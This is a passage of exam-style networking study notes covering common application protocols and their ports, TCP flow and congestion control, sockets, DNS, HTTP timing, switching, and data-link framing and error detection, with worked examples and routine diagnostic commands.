| `A` | Maps a domain to an IPv4 address |
| `AAAA` | Maps a domain to an IPv6 address |
| `CNAME` | Alias for another domain name |
| `MX` | Specifies mail servers |
| `NS` | Specifies authoritative name servers |
| `TXT` | Stores text information, often used for verification/security |

**Example:**

```text
example.com
     ↓
DNS Resolver
     ↓
DNS Server
     ↓
192.0.2.10
```

#### DHCP (Dynamic Host Configuration Protocol)

Hotel Receptionist Analogy: When you check into a hotel, you don’t get to pick your own room number. The receptionist checks which rooms are empty, hands you a key to Room 304, and tells you where the elevator and breakfast area are. DHCP automatically provides network configuration to devices when they join a network.

In Networking: When your phone or laptop connects to Wi-Fi, it doesn't have an address yet. The router (the receptionist) uses DHCP to automatically hand your device an empty IP Address (your room number) and tells it how to reach the internet.

A DHCP server can provide:

- IP address
- Subnet mask
- Default gateway
- DNS server
- Lease duration

The typical DHCP process is called **DORA**:

1. **Discover** — client broadcasts a request for a DHCP server.
2. **Offer** — DHCP server offers an IP configuration.
3. **Request** — client requests the offered configuration.
4. **ACK** — server confirms the assignment.

**Ports:**

- DHCP server: `UDP 67`
- DHCP client: `UDP 68`

Without DHCP, devices would need to be manually configured with network settings.

#### FTP (File Transfer Protocol)

FTP is an application-layer protocol used to **transfer files between a client and a server**.

FTP supports operations such as:

- Uploading files
- Downloading files
- Listing directories
- Creating directories
- Renaming files
- Deleting files

**Control connection:** `TCP 21`

Traditional FTP does **not encrypt credentials or file contents**, making it unsuitable for sensitive communication over untrusted networks.

#### SFTP (SSH File Transfer Protocol)

SFTP provides secure file transfer through **SSH**.

It encrypts:

- Authentication credentials
- Commands
- File contents
- Directory information

**Common port:** `TCP 22`

SFTP should not be confused with **FTPS**, which is FTP secured using TLS. SFTP is a separate protocol that operates through SSH.

#### TFTP (Trivial File Transfer Protocol)

TFTP is a very simple protocol for transferring files over **UDP port 69**. It has no login, no directory listing, and no encryption, and it is meant for small, trusted, automated transfers.

| Feature | TFTP | FTP |
| --- | --- | --- |
| Transport | UDP 69 | TCP 21 (control) + 20 (data) |
| Authentication | None | Username/password |
| Encryption | None | None (FTPS/SFTP add it) |
| Directory listing | No | Yes |
| Reliability | Own stop-and-wait ACKs | TCP |
| Code size | Tiny (fits in firmware/ROM) | Larger |

**How it works**

- The client sends a **RRQ** (read request) or **WRQ** (write request) to server port 69.
- Data moves in **fixed 512-byte blocks** (**DATA**), and each block must be acknowledged (**ACK**) before the next is sent (**stop-and-wait**). An **ERROR** packet reports problems.
- The server answers from a **new ephemeral port** (the transfer ID), so firewalls must allow the return traffic.
- A block shorter than 512 bytes marks the end of the file. The `blksize` option (RFC 2348) allows larger blocks for speed.

**Where it is used**

- **PXE / network boot:** DHCP options 66/67 tell the client the TFTP server and boot file (also used by thin clients).
- Backing up and restoring **router and switch configs and IOS images** (`copy running-config tftp:`).
- Loading **VoIP phone firmware** and configuration, and booting embedded devices.

```bash
sudo apt install tftpd-hpa                       # server, root dir usually /srv/tftp
tftp 192.168.1.10                                # client
tftp> get config.txt
tftp> put backup.cfg
```

```text
Router# copy running-config tftp:
Router# copy tftp: flash:
```

**Security:** because TFTP has no authentication, restrict it by source IP or ACL, serve a dedicated read-only directory, and avoid exposing UDP 69 to the internet. Prefer SFTP or SCP for anything sensitive.

#### SSH (Secure Shell)

SSH is a secure protocol used for **remote login, command execution, and secure file transfer**.

It encrypts communication between the client and server.

**Common port:** `TCP 22`

Common SSH uses include:

- Remote server administration
- Running commands remotely
- Secure file transfer
- Port forwarding/tunneling
- Git operations over SSH

Example:

```text
Administrator
     ↓
   SSH
     ↓
Remote Server
     ↓
Execute commands securely
```

SSH can authenticate users using passwords or, preferably in many administrative environments, **public-key authentication**.

#### Telnet

Telnet is an old protocol (RFC 854) for **remote command-line access** over **TCP port 23**. It uses the **NVT** (Network Virtual Terminal), a simple 7-bit ASCII terminal model, and negotiates options with `IAC` commands (`DO`, `DONT`, `WILL`, `WONT`) for things like echo and window size.

Telnet does **not encrypt** anything. Usernames, passwords, and every command travel in clear text, so anyone who can capture the traffic can read it (in Wireshark, *Follow TCP Stream* shows the full session).

```text
Telnet → Unencrypted → Insecure
SSH    → Encrypted   → Secure replacement
```

| | Telnet | SSH |
| --- | --- | --- |
| Port | TCP 23 | TCP 22 |
| Encryption | None | Yes |
| Authentication | Password in clear text | Password or public key |
| Integrity | None | Yes |
| Use today | Legacy gear, labs | Standard for remote administration |

**Where it is still seen**

- Old routers, switches, industrial devices, and IoT equipment. Devices left with Telnet and default passwords were recruited by the Mirai botnet.
- Network labs (CCNA). On devices Telnet is configured under the VTY lines.
- As a **raw TCP client to test a port or talk to a text-based service**:

```bash
telnet mail.example.com 25                 # manual SMTP session
EHLO test.local
MAIL FROM:<a@test.local>
RCPT TO:<b@example.com>
QUIT

telnet www.example.com 80                  # manual HTTP request
GET / HTTP/1.0
(press Enter twice)
```

Use `Ctrl+]` then `quit` to leave a Linux `telnet` session.

**Commands**

```text
# Cisco router/switch
Router# telnet 10.0.0.2            ! open a session from the device
(Ctrl+Shift+6, then x)             ! suspend the session and return to the local prompt
Router# show sessions
Router# resume 1
Router# disconnect 1
Router(config)# line vty 0 4
Router(config-line)# login local
Router(config-line)# transport input ssh      ! allow SSH only (blocks Telnet)
```

```cmd
:: Windows: the Telnet client is not installed by default
dism /online /Enable-Feature /FeatureName:TelnetClient
:: Better for port testing:
powershell Test-NetConnection mail.example.com -Port 25
```

```bash
nc -zv host 443                            # modern port test
openssl s_client -connect host:993         # test an encrypted service
```

**Security:** disable the Telnet server (`telnetd`, `transport input telnet`), allow only SSH, restrict VTY access with `access-class`, and never expose TCP 23 to the internet.

#### SMTP (Simple Mail Transfer Protocol)

SMTP is used primarily for **sending and relaying email**.

A simplified email flow is:

```text
Email Client
     ↓
SMTP Server
     ↓
Sender Mail Server
     ↓
Recipient Mail Server
```

Common SMTP ports include:

| Port | Common use |
| --: | --- |
| `25` | Server-to-server mail transfer |
| `587` | Mail submission, commonly with authentication |
| `465` | SMTP over implicit TLS in common deployments |

SMTP is primarily a **mail sending/transfer protocol**. It does not normally provide the mechanism used by an email client to retrieve messages from a mailbox.

#### POP3 (Post Office Protocol version 3)

POP3 is an email retrieval protocol used by clients to **download messages from a mail server**.

**Common ports:**

- `110` — POP3
- `995` — POP3 over TLS

POP3 traditionally focuses on downloading messages to the client and can be configured to remove messages from the server after download.

It is useful for simpler email access but provides less flexible synchronization than IMAP.

#### IMAP (Internet Message Access Protocol)

IMAP is an email retrieval and synchronization protocol.

Unlike traditional POP3 usage, IMAP keeps messages on the server and allows clients to synchronize:

- Emails
- Folders
- Read/unread status
- Flags
- Message state

**Common ports:**

- `143` — IMAP
- `993` — IMAP over TLS

IMAP is generally better suited to users who access the same mailbox from **multiple devices**.

#### ICMP (Internet Control Message Protocol)

"Return to Sender" & "Are You There?" Analogy: When you mail a letter to a house that doesn't exist, the post office doesn't just throw it away silently—they send it back with a stamp saying "Address Unknown." Or, if you are hiking in a canyon, you might yell "Hello!" just to hear an echo and confirm the canyon wall is still there.

In Networking: ICMP isn't used to send actual files, videos, or webpages. Instead, it is the network's diagnostic and error-reporting messenger.
• When a website is down, ICMP sends a message back to your computer saying "Destination Unreachable."
• When tech support runs a Ping test to check if your internet is working, they are using ICMP to yell "Are you there?" to a server and timing how fast it yells back.

ICMP is a network-layer control and diagnostic protocol used by IP networks.

It is **not a transport protocol like TCP or UDP**.

ICMP is commonly used for:

- Error reporting
- Network diagnostics
- Reachability testing
- Path troubleshooting

**Ping** uses ICMP Echo Request and Echo Reply messages.

```text
Host A
  │
  │ ICMP Echo Request
  ↓
Host B
  │
  │ ICMP Echo Reply
  ↓
Host A
```

Tools such as `ping` use ICMP to determine whether a destination is reachable and measure round-trip time.

`traceroute`/`tracert` can also use ICMP messages, depending on the operating system and implementation.

#### ARP (Address Resolution Protocol)

Shouting in a Crowded Room Analogy: Imagine you are in a room full of people and you need to hand a letter to "John." You know his name, but you have no idea what he looks like. So, you yell out, "Hey! Who here is John?" John raises his hand and says, "That’s me, I'm wearing the red shirt." Now you can walk over and hand him the letter.

In Networking: Devices have two types of addresses: an IP address (like a person's name, which can change) and a MAC address (like their physical face, permanently burned into the hardware). Computers actually need the physical MAC address to send data over cables or Wi-Fi. ARP is the system a computer uses to shout across the local network, "Who has IP address 192.168.1.5?" so it can learn that device's physical MAC address.


ARP is used on IPv4 local networks to determine the **MAC address associated with an IPv4 address**.

For example:

```text
IPv4 address: 192.168.1.20
        ↓
      ARP
        ↓
MAC address: AA:BB:CC:DD:EE:FF
```

A device can send an ARP request asking:

```text
Who has 192.168.1.20?
```

The device owning that IP address responds with its MAC address.

ARP operates within the **local Layer 2 network/broadcast domain**.

> IPv6 does not use ARP. IPv6 uses **Neighbor Discovery Protocol (NDP)** instead.

#### SNMP (Simple Network Management Protocol)

SNMP is used to **monitor and manage network devices** such as:

- Routers
- Switches
- Firewalls
- Servers
- Printers
- Access points

SNMP can provide information such as:

- CPU utilization
- Memory usage
- Interface status
- Interface traffic
- Device uptime
- Error counters

**Common ports:**

- `UDP 161` — SNMP queries/operations
- `UDP 162` — SNMP traps/notifications

A monitoring system can periodically query devices:

```text
Network Monitoring Server
          ↓
       SNMP Query
          ↓
Router / Switch
          ↓
     SNMP Response
          ↓
Network Monitoring Server
```

SNMP versions differ in security capabilities. **SNMPv3** provides significantly stronger security features than older versions.

#### NTP (Network Time Protocol)

NTP synchronizes the clocks of networked devices.

**Common port:** `UDP 123`

Accurate time is important for:

- Log correlation
- Security investigations
- Authentication systems
- Certificates
- Distributed applications
- Scheduled tasks

A simplified NTP hierarchy is:

```text
Reference Time Source
        ↓
   NTP Server
        ↓
 Routers / Servers
        ↓
 Client Devices
```

NTP allows devices to maintain clocks that are closely synchronized with a common time source.

#### Protocol Summary

| Protocol | Purpose | Common Port |
| --- | --- | --: |
| TCP | Reliable transport | Various |
| UDP | Fast connectionless transport | Various |
| HTTP | Web communication | TCP 80 |
| HTTPS | Secure web communication | TCP 443 |
| DNS | Domain name resolution | UDP/TCP 53 |
| DHCP | Automatic IP configuration | UDP 67/68 |
| FTP | File transfer | TCP 21 |
| SFTP | Secure file transfer over SSH | TCP 22 |
| SSH | Secure remote access | TCP 22 |
| Telnet | Unencrypted remote access | TCP 23 |
| SMTP | Sending/relaying email | TCP 25/465/587 |
| POP3 | Email retrieval | TCP 110/995 |
| IMAP | Email retrieval/synchronization | TCP 143/993 |
| ICMP | Diagnostics and network control | No TCP/UDP port |
| ARP | IPv4-to-MAC resolution | No TCP/UDP port |
| SNMP | Network monitoring/management | UDP 161/162 |
| NTP | Time synchronization | UDP 123 |
| TFTP | Simple file transfer (network boot, device configs and firmware) | UDP 69 |

# TCP In Depth: Header, Sequence Numbers, Connection States, Flow Control and Congestion Control

#### TCP Overview and Header

TCP is **connection-oriented, reliable, full-duplex, point-to-point, byte-stream** delivery between two processes, with flow control and congestion control. It does not support multicast or broadcast.

| Field | Size |
| --- | --- |
| Source port, destination port | 16 bits each |
| Sequence number | 32 bits |
| Acknowledgement number | 32 bits |
| Header length (data offset) | 4 bits, in 32-bit words (5 to 15, so 20 to 60 B) |
| Flags | URG, ACK, PSH, RST, SYN, FIN (plus ECE, CWR, NS) |
| Window (receiver window, rwnd) | 16 bits (maximum 65,535 B without the window-scale option) |
| Checksum | 16 bits, covers header + data + pseudo-header |
| Urgent pointer | 16 bits |
| Options | up to 40 B: MSS, window scale, SACK, timestamps |

**MSS** (maximum segment size) is the maximum **data** in one segment, usually MTU - 40 B (20 B IP + 20 B TCP header), so 1460 B on Ethernet.

#### Sequence and Acknowledgement Numbers

- TCP numbers **bytes**, not segments. A segment's sequence number is the number of its **first data byte**.
- The ACK number is the **next byte expected** (cumulative acknowledgement): ACK = n means all bytes up to n - 1 have been received.
- **SYN and FIN each consume one sequence number.** A pure ACK (no data) consumes none.
- *Example:* the client's first data byte has sequence number 1001. It sends three segments of 500 B with sequence numbers 1001, 1501 and 2001. The server's acknowledgement for all of them is **2501**.
- **Wraparound:** with 32-bit sequence numbers, data sent at rate R wraps after 2^32 / R seconds. To avoid ambiguity with old duplicate segments that live up to T seconds, require **R <= 2^32 bytes / T**. For T = 60 s this is about 71.6 MB/s, about 573 Mbps.

#### Connection Management Details

- **Handshake:** client sends SYN (seq = x), server replies SYN + ACK (seq = y, ack = x + 1), client sends ACK (seq = x + 1, ack = y + 1). Data may ride in the third segment. The initial sequence numbers are chosen randomly or from a clock.
- A **SYN flood** attack fills the server's half-open connection queue. SYN cookies are the defence.
- **Termination:** A sends FIN, B sends ACK (A has finished sending, B may still send: a **half-close**), B sends FIN when done, A sends ACK. The side that sends the final ACK enters **TIME\_WAIT for 2 x MSL** (maximum segment lifetime), so that a lost last ACK can be resent and old segments die out. **RST** aborts a connection.
- **Client states:** CLOSED, SYN\_SENT, ESTABLISHED, FIN\_WAIT\_1, FIN\_WAIT\_2, TIME\_WAIT, CLOSED. **Server states:** CLOSED, LISTEN, SYN\_RCVD, ESTABLISHED, CLOSE\_WAIT, LAST\_ACK, CLOSED.

#### Flow Control

Flow control stops a fast sender from overflowing a slow **receiver**.

- The receiver advertises **rwnd = RcvBuffer - (LastByteRcvd - LastByteRead)** in every ACK.
- The sender keeps **LastByteSent - LastByteAcked <= rwnd**. This is a **sliding window** protocol, with cumulative ACKs.
- **Zero window:** if rwnd = 0 the sender stops, and a **persist timer** makes it send 1-byte probes so that it learns when space opens.
- **Silly window syndrome** (tiny windows or tiny segments, wasting bandwidth). Receiver side fix, **Clark's solution:** do not advertise a window until it is at least min(MSS, half the buffer). Sender side fix, **Nagle's algorithm:** send the first small piece immediately, but buffer further small data until the outstanding data is acknowledged or a full MSS has accumulated.
- **Delayed ACK:** the receiver waits up to about 500 ms, or acknowledges every second full segment, to save ACK traffic.
- **Throughput limited by window = W / RTT.** Link utilisation = min(1, W / (B x RTT)), where B x RTT is the bandwidth-delay product.

*Example.* B = 1 Gbps and RTT = 100 ms give BDP = 10^9 x 0.1 = 10^8 bits = 12.5 MB. With the maximum 65,535 B window, throughput = 65,535 x 8 / 0.1 = about 5.24 Mbps, which is about 0.5% utilisation. This is why the **window scale option** exists. Another example: a 65,535 B window on a 100 Mbps link with RTT 50 ms gives 65,535 x 8 / 0.05 = about 10.49 Mbps (about 10.5% utilisation).

#### Reliable Delivery and Timers

- Lost segments are detected by **timeout (RTO)** or by **three duplicate ACKs** (four identical ACKs in total), which triggers **fast retransmit** without waiting for the timer.
- **RTT estimation:** EstimatedRTT = (1 - alpha) x EstimatedRTT + alpha x SampleRTT (alpha = 1/8). DevRTT = (1 - beta) x DevRTT + beta x |SampleRTT - EstimatedRTT| (beta = 1/4). **RTO = EstimatedRTT + 4 x DevRTT.**
- **Karn's algorithm:** do not take RTT samples from retransmitted segments. After a timeout **double the RTO** (exponential backoff).
- TCP's retransmission behaviour sits between Go-Back-N and Selective Repeat: ACKs are cumulative (like GBN), but out-of-order segments are usually buffered, and SACK allows selective retransmission.

#### Congestion Control

Congestion control protects the **network** (routers' queues) from too much total traffic. The sender keeps a congestion window **cwnd**, and its **actual window = min(cwnd, rwnd)**. The slow-start threshold is **ssthresh**.

- **Slow start:** cwnd starts at 1 MSS and increases by 1 MSS **per ACK**, so it **doubles every RTT** (exponential). It continues until cwnd reaches ssthresh. Reaching a window of W MSS takes about log2(W) RTTs.
- **Congestion avoidance (additive increase):** once cwnd >= ssthresh, increase by **1 MSS per RTT** (about MSS x MSS / cwnd per ACK).
- **On timeout (loss):** ssthresh = cwnd / 2, cwnd = 1 MSS, go back to slow start (both Tahoe and Reno).
- **On 3 duplicate ACKs:** **Tahoe** treats it like a timeout (ssthresh = cwnd / 2, cwnd = 1 MSS). **Reno** does fast retransmit then **fast recovery**: ssthresh = cwnd / 2, cwnd = ssthresh (+ 3 MSS for the three dup ACKs), grows by 1 per extra dup ACK, and on the new ACK sets cwnd = ssthresh and continues in congestion avoidance (linear).
- This pattern is **AIMD** (additive increase, multiplicative decrease). It gives a **sawtooth**: if cwnd peaks at W, it falls to W/2 and climbs by 1 MSS per RTT, so the **average window is 3W/4** and the loss period is W/2 RTTs. Average throughput is about (3/4) x W x MSS / RTT.

**Worked trace (GATE convention).** Initial ssthresh = 8 MSS, cwnd = 1 MSS. Values per RTT: 1, 2, 4, **8** (reaches ssthresh), then 9, 10, 11, 12. A timeout occurs at cwnd = 12, so ssthresh = 12 / 2 = **6** and cwnd = 1. Next: 1, 2, 4, **6** (slow-start doubling from 4 is capped at ssthresh), 7, 8, and so on. If a Reno 3-dup-ACK happened at cwnd = 12 instead, the next cwnd would be 6, then 7, 8, 9.

**Counting RTTs in slow start.** RTT k sends 2^(k-1) segments, so after k RTTs a total of 2^k − 1 segments have been sent. To send N segments you need **k = ceil(log2(N + 1))** RTTs. For N = 100: after 6 RTTs 63 segments, after 7 RTTs 127, so **7 RTTs** (plus 1 RTT for the handshake if the question includes it).

**Receiver window cap.** The sender's window is **min(cwnd, rwnd)**. If rwnd = 8 MSS and ssthresh = 32, cwnd grows 1, 2, 4, 8 and then stays at 8. Throughput is then rwnd / RTT, no matter how large cwnd would be.

**Throughput under loss.** With loss probability p the long-run TCP throughput is approximately **1.22 x MSS / (RTT x sqrt(p))** (Mathis formula). In the AIMD sawtooth, with peak W the average window is 3W/4.

| Variant | Note |
| --- | --- |
| Tahoe | Slow start, congestion avoidance, fast retransmit |
| Reno | Adds fast recovery |
| NewReno | Better recovery from multiple losses in one window |
| CUBIC, BBR | Modern high-bandwidth variants (CUBIC is the Linux default) |

#### TCP Exam Traps

- **Flow control = receiver's buffer (rwnd). Congestion control = network capacity (cwnd).** Sender window = min of the two.
- ACK number = next expected byte, not the last received byte. SYN and FIN consume one sequence number.
- After a **timeout** cwnd resets to 1. After 3 dup ACKs in **Reno** cwnd becomes ssthresh (half). Tahoe resets to 1 in both cases.
- In slow start cwnd grows by one MSS per **ACK** (doubling per RTT). In congestion avoidance it grows by one MSS per **RTT**.
- The TCP window maximum is 65,535 B unless window scaling is used. High-BDP links are the standard use case.
- The TCP checksum is mandatory. The UDP checksum is optional in IPv4.

# UDP Details and the Socket API

#### UDP Header

UDP has an **8-byte header**: source port, destination port, length (header + data), checksum. It is connectionless, unreliable, with no flow control, no congestion control and no ordering. It preserves message boundaries. Maximum UDP payload = 65,535 - 20 - 8 = 65,507 B. The UDP checksum is optional in IPv4.

| Feature | TCP | UDP |
| --- | --- | --- |
| Header | 20 to 60 B | 8 B |
| Data unit | Byte stream (no message boundaries) | Datagrams (boundaries kept) |
| Multicast / broadcast | No | Yes |

#### Socket API

A **socket** is the endpoint through which an application sends and receives data. The OS identifies the process using **(IP address, port)**. Port ranges: **0 to 1023 well-known, 1024 to 49151 registered, 49152 to 65535 dynamic (ephemeral)**.

**TCP call sequence**

| Step | Server | Client |
| --- | --- | --- |
| 1 | socket(): create | socket(): create |
| 2 | bind(): attach to an IP and port | (OS picks an ephemeral port automatically) |
| 3 | listen(): mark as passive, set backlog queue |  |
| 4 | accept(): **blocks** until a client connects, **returns a new socket** | connect(): triggers the 3-way handshake |
| 5 | recv() / send() on the new socket | send() / recv() |
| 6 | close() | close() |

```
# TCP server (Python)
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', 8080))
s.listen(5)
conn, addr = s.accept()
data = conn.recv(1024)
conn.sendall(data.upper())
conn.close()

# TCP client
c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
c.connect(('127.0.0.1', 8080))
c.sendall(b'hello')
print(c.recv(1024))
c.close()
```

**UDP** uses socket(SOCK\_DGRAM), bind() on the server, and **sendto() / recvfrom()**. There is no listen(), accept() or connect() (connect() is optional and only sets a default peer).

Key facts:

- The server has a **listening socket** (used only for incoming connection requests) and accept() returns a **new connected socket per client**. A web server on port 80 therefore serves many clients on the same port.
- A **TCP connection is identified by the 4-tuple (source IP, source port, destination IP, destination port)**. A **UDP socket is identified by (destination IP, destination port)** only.
- TCP is a byte stream: one send() may be delivered by several recv() calls, and several send() calls may arrive in one recv(). The application must mark message boundaries.
- The listen() **backlog** limits the queue of pending connections.
- Concurrent servers use fork(), threads, or select() / poll() to multiplex many sockets.
- accept() returns a **new** socket. The listening socket stays open.

# DNS In Depth

#### Hierarchy of Name Servers

DNS is a **distributed, hierarchical database** run by many name servers.

- **Root servers:** 13 logical servers (A to M), each replicated at many sites using anycast. They know the TLD servers.
- **TLD servers:** one set for each top-level domain (.com, .org, .edu, .in). They know the authoritative servers below them.
- **Authoritative servers:** hold the actual records for an organisation's names.
- **Local (default) name server / resolver:** run by the ISP or institution. Hosts send all queries to it, and it does the work and **caches** the answers.

A name is read right to left: in www.cse.example.edu the root is above .edu, and edu is above example, and so on.

#### Additional Record Types

| Type | Meaning |
| --- | --- |
| PTR | IP address to hostname (reverse lookup, in the in-addr.arpa domain) |
| SOA | Start of authority (zone parameters) |

A DNS record is **(Name, Value, Type, TTL)**. TTL controls how long a record may be cached.

#### Recursive vs Iterative Queries

- **Recursive query:** the server must return the final answer (or an error). A host normally sends a recursive query to its local server.
- **Iterative query:** the server returns either the answer or a **referral** to another server. The local server usually queries root, TLD and authoritative servers iteratively.

Typical flow with empty caches: host to local server (recursive), local server to root (referral to .com), to TLD (referral to the authoritative server), to authoritative (A record), then the local server caches the answer and replies. That is 4 query-reply pairs (8 messages). A reply from the authoritative server is an **authoritative answer**. A reply served from a cache is **non-authoritative**.

**Delay calculation:** total DNS time = RTT(host to local server) + sum of RTTs from the local server to each server it contacts. If the answer is cached at the local server, only the first RTT is paid.

#### DNS Message and Transport

The header is **12 bytes**: ID (16 bits, copied from query to reply), flags (16 bits, including QR, AA, TC, RD, RA), and four 16-bit counts (questions, answers, authority records, additional records). Replies larger than 512 B set the TC bit and the query is retried over **TCP**. Zone transfers use TCP.

#### DNS Exam Traps

- DNS usually uses **UDP**, but TCP for zone transfer. Do not say only UDP.
- NS and MX records give **hostnames**, so a matching A record is also needed (normally supplied in the additional section).

# HTTP In Depth

#### Basics

HTTP is a **client-server**, request-response protocol over **TCP port 80** (HTTPS uses TLS on port 443). It is **stateless**: the server keeps no memory of earlier requests, and state is added with **cookies**. A **URL** has the form scheme://host:port/path?query.

#### Message Format

**Request:** request line (METHOD SP URL SP VERSION CRLF), header lines, a **blank line**, then an optional body. **Response:** status line (VERSION SP code SP phrase), header lines, blank line, body.

**Methods:** GET (fetch), HEAD (headers only), POST (send data, may change state), PUT (replace or store), DELETE, OPTIONS, TRACE, CONNECT. **Safe** methods (no state change): GET, HEAD, OPTIONS. **Idempotent** (repeating has the same effect): GET, HEAD, PUT, DELETE, OPTIONS, TRACE. **POST is neither safe nor idempotent.**

**Status codes:**

| Range | Class | Common codes |
| --- | --- | --- |
| 1xx | Informational | 100 Continue |
| 2xx | Success | 200 OK, 201 Created, 204 No Content |
| 3xx | Redirection | 301 Moved Permanently, 302 Found, 304 Not Modified |
| 4xx | Client error | 400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found |
| 5xx | Server error | 500 Internal Server Error, 503 Service Unavailable |

**Common headers:** Host (mandatory in HTTP/1.1, lets one IP serve many sites), User-Agent, Accept, Connection (keep-alive or close), Content-Length, Content-Type, If-Modified-Since, ETag, Cache-Control, Cookie, Set-Cookie.

#### Non-Persistent vs Persistent Connections (timing questions)

- **Non-persistent (HTTP/1.0 default):** a new TCP connection for **every object**. Each object costs **2 RTT** (1 RTT for the TCP handshake, 1 RTT for request and response) plus its transmission time.
- **Persistent (HTTP/1.1 default):** the connection stays open. After the first object, each further object costs **1 RTT**. **Without pipelining** the client requests the next object only after receiving the previous one. **With pipelining** requests go back to back, so all remaining objects arrive after about **1 RTT**.

For a base page plus n small objects (ignoring transmission time; add DNS time if given):

| Mode | Total time |
| --- | --- |
| Non-persistent, serial | (n + 1) x 2 RTT |
| Non-persistent, p parallel connections | 2 RTT (base) + ceil(n / p) x 2 RTT |
| Persistent, no pipelining | 2 RTT (base) + n x RTT |
| Persistent, with pipelining | 2 RTT (base) + 1 RTT |

*Example.* RTT = 100 ms, base page + 10 objects. Non-persistent serial: 11 x 200 = 2.2 s. Persistent without pipelining: 200 + 10 x 100 = 1.2 s. Persistent with pipelining: 200 + 100 = 0.3 s. **HTTP/2** multiplexes many streams over one connection and compresses headers. **HTTP/3** runs over QUIC (on UDP).

#### HTTP Cookies (the four components)

(1) a **Set-Cookie** header in the response, (2) a **Cookie** header in later requests, (3) a cookie file kept on the user's computer and managed by the browser, (4) a **back-end database** at the website. Uses: login sessions, shopping carts, tracking.

#### Web Caching (Proxy Server)

A proxy cache returns a stored copy on a hit and otherwise fetches from the origin server and stores the object. A **conditional GET** (If-Modified-Since) lets the cache check freshness: the server replies **304 Not Modified** with no body if the copy is current. **Average delay = h x d\_cache + (1 - h) x d\_origin**, where h is the hit rate. Traffic on the access link falls to (1 - h) of the original.

#### HTTP Exam Traps

- HTTP is stateless. Cookies, not HTTP itself, remember the user.
- Count 2 RTT per object only for non-persistent connections.
- 304 has no message body. 404 is a client error, 500 a server error.

# Switches and Routers

#### Switch

A Layer 2 device that connects devices within the same LAN, forwarding frames based on MAC addresses. Learns MAC addresses via the CAM table and forwards traffic intelligently, unlike a hub which broadcasts to all ports.

**Layer 3 Switch**: Adds routing capability, can perform both switching and basic inter-VLAN routing.

#### Router

A Layer 3 device that connects different networks and forwards packets based on IP addresses, using a routing table to determine the best path.

### Switch vs Router

| Switch | Router |
| --- | --- |
| Layer 2 (some Layer 3) | Layer 3 |
| Connects devices within a LAN | Connects different networks |
| Uses MAC addresses | Uses IP addresses |
| Uses CAM table | Uses routing table |

# MAC Address

A 48-bit (6-byte) physical address burned into a network interface card (NIC), written in hexadecimal (e.g., 00:1A:2B:3C:4D:5E).

#### Structure

- First 24 bits (OUI - Organizationally Unique Identifier): Identifies the manufacturer.
- Last 24 bits: Unique identifier assigned by the manufacturer.

#### Key Points

- Operates at Layer 2 (Data Link)
- Unique globally (in theory)
- Can be spoofed via software
- Unlike IP addresses, MAC addresses don't change when a device moves networks

# CAM Table

The Content Addressable Memory (CAM) table is used by switches to map MAC addresses to physical switch ports.

#### How It Works

1. Switch receives a frame and inspects the source MAC address.
2. It records that MAC-to-port mapping in the CAM table.
3. For the destination, it checks the CAM table; if found, forwards only to that port; if not found, floods the frame to all ports except the incoming one.

#### CAM Table Overflow Attack

An attacker floods a switch with fake MAC addresses to exhaust CAM table memory, forcing it to flood all traffic to every port (acting like a hub), enabling packet sniffing. Mitigated with port security.

# Data Link Layer: Framing, Error Detection and Flow Control (ARQ)

#### Services of the Data Link Layer

Framing, hop-to-hop reliable delivery, error detection (and sometimes correction), flow control, and medium access control (for shared links). Sub-layers: **LLC** and **MAC**.

#### Framing

The receiver needs to know where frames start and end.

- **Character count:** a length field at the start. Breaks if the count is corrupted.
- **Flag bytes with byte stuffing:** a flag byte marks the boundary. If the flag (or the escape byte) appears in the data, an **ESC byte is inserted before it**.
- **Flag bits with bit stuffing:** the flag is 01111110. The sender inserts a **0 after every five consecutive 1s** in the data. The receiver removes a 0 that follows five 1s. Example: data 0111111011111 becomes 011111010111110. The worst case is all 1s, needing 1 extra bit per 5 data bits (20% overhead).
- **Physical layer coding violations** are used in some encodings.

#### Error Detection and Correction

- **Single parity bit** detects any **odd** number of bit errors and fails for an even number. **2-D parity** detects all 1, 2 and 3-bit errors and corrects any single-bit error.
- **Internet checksum** (IP header, TCP, UDP, ICMP): add the data as 16-bit words using one's complement arithmetic (carry out of the top is added back at the bottom), then complement the sum. The receiver adds everything including the checksum and the result must be all 1s. *8-bit example:* 10110011 (179) + 01100101 (101) = 280, wrap the carry to get 00011001 (25), complement gives 11100110 (230). Receiver: 179 + 101 + 230 = 510, wrap the carry to get 11111111, so no error.
- **CRC:** choose a generator G of r + 1 bits (degree r). Append **r zeros** to the data, divide by G using **modulo-2 (XOR) division**, and the r-bit remainder is the CRC, transmitted after the data. The receiver divides the whole frame by G and a **zero remainder** means no detected error. *Example:* data 1101011111, G = 10011 (r = 4): dividend 11010111110000, remainder 0010, frame 11010111110010. Another: data 1001 with G = 1011 gives remainder 110 and frame 1001110.
- CRC guarantees: detects **all single-bit errors** if G has at least two terms and a non-zero constant term; detects **all burst errors of length <= r** (a burst of length r + 1 escapes with probability 1/2^(r-1), longer bursts with 1/2^r); detects **all odd numbers of errors** if G is divisible by (x + 1), meaning an even number of 1s in G. Ethernet uses **CRC-32** (4-byte FCS).
- **Hamming code:** for m data bits the number of parity bits r satisfies **2^r >= m + r + 1** (m = 4 → r = 3, m = 8 → r = 4, m = 11 → r = 4). Parity bits sit at positions 1, 2, 4, 8, ... and parity bit 2^i checks every position whose binary form has that bit set (p1: 1,3,5,7 / p2: 2,3,6,7 / p4: 4,5,6,7). **Hamming distance** d between codewords is the number of differing bit positions. A code with minimum distance d **detects up to d − 1 errors** and **corrects up to floor((d − 1) / 2)**. Standard Hamming codes have d = 3 (one-bit correction, two-bit detection with an extra overall parity bit).

  *Encode data 1011 (even parity).* Positions p1 p2 d3 p4 d5 d6 d7 = _ _ 1 _ 0 1 1. p1 covers 3,5,7 = 1 + 0 + 1 → 0. p2 covers 3,6,7 = 1 + 1 + 1 → 1. p4 covers 5,6,7 = 0 + 1 + 1 → 0. Codeword = **0110011**.

  *Decode with an error.* Received 0110111 (position 5 flipped). Check p1 (1,3,5,7): 0 + 1 + 1 + 1 = odd → c1 = 1. Check p2 (2,3,6,7): 1 + 1 + 1 + 1 = even → c2 = 0. Check p4 (4,5,6,7): 0 + 1 + 1 + 1 = odd → c4 = 1. Syndrome c4c2c1 = 101 = **5**, so flip position 5. A syndrome of 0 means no error.

#### Flow Control and ARQ Protocols

